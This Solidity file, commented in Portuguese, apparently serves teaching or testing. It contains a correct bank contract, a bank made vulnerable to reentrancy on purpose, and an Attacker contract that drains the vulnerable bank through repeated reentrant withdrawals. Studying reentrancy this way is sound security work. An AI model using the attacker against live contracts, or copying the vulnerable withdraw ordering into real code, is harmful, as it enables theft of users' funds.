// SPDX-License-Identifier: MIT
pragma solidity ^0.8.27;

/// Banco simples, escrito no subconjunto MiniSol, em duas versões: uma correta e uma vulnerável
/// a reentrância, mais um contrato atacante.
/// Invariante esperado: address(this).balance >= soma dos saldos registrados.

interface IBank {
    function deposit() external payable;
    function withdraw() external;
}

/// Versão correta: zera o saldo antes da chamada externa (checks-effects-interactions).
contract Bank {
    mapping(address => uint256) public balances;

    event Deposit(address indexed account, uint256 amount);
    event Withdrawal(address indexed account, uint256 amount);

    error NothingToWithdraw();
    error TransferFailed();

    function deposit() public payable {
        balances[msg.sender] += msg.value;
        emit Deposit(msg.sender, msg.value);
    }

    function withdraw() public {
        uint256 amount = balances[msg.sender];
        if (amount == 0) revert NothingToWithdraw();
        balances[msg.sender] = 0;
        (bool ok, ) = msg.sender.call{value: amount}("");
        if (!ok) revert TransferFailed();
        emit Withdrawal(msg.sender, amount);
    }
}

/// Versão vulnerável: zera o saldo depois da chamada externa. Um atacante reentra em
/// withdraw a partir de receive e saca o mesmo saldo várias vezes.
contract VulnerableBank {
    mapping(address => uint256) public balances;

    event Deposit(address indexed account, uint256 amount);
    event Withdrawal(address indexed account, uint256 amount);

    error NothingToWithdraw();
    error TransferFailed();

    function deposit() public payable {
        balances[msg.sender] += msg.value;
        emit Deposit(msg.sender, msg.value);
    }

    function withdraw() public {
        uint256 amount = balances[msg.sender];
        if (amount == 0) revert NothingToWithdraw();
        (bool ok, ) = msg.sender.call{value: amount}("");
        if (!ok) revert TransferFailed();
        balances[msg.sender] = 0;
        emit Withdrawal(msg.sender, amount);
    }
}

/// Atacante: deposita e saca; a cada pagamento recebido, reentra em withdraw enquanto o banco
/// tiver saldo suficiente (até um limite de reentradas).
contract Attacker {
    IBank public immutable bank;
    uint256 public reentries;
    uint256 public constant MAX_REENTRIES = 10;

    constructor(IBank target) {
        bank = target;
    }

    function attack() public payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance >= msg.value && reentries < MAX_REENTRIES) {
            reentries += 1;
            bank.withdraw();
        }
    }
}
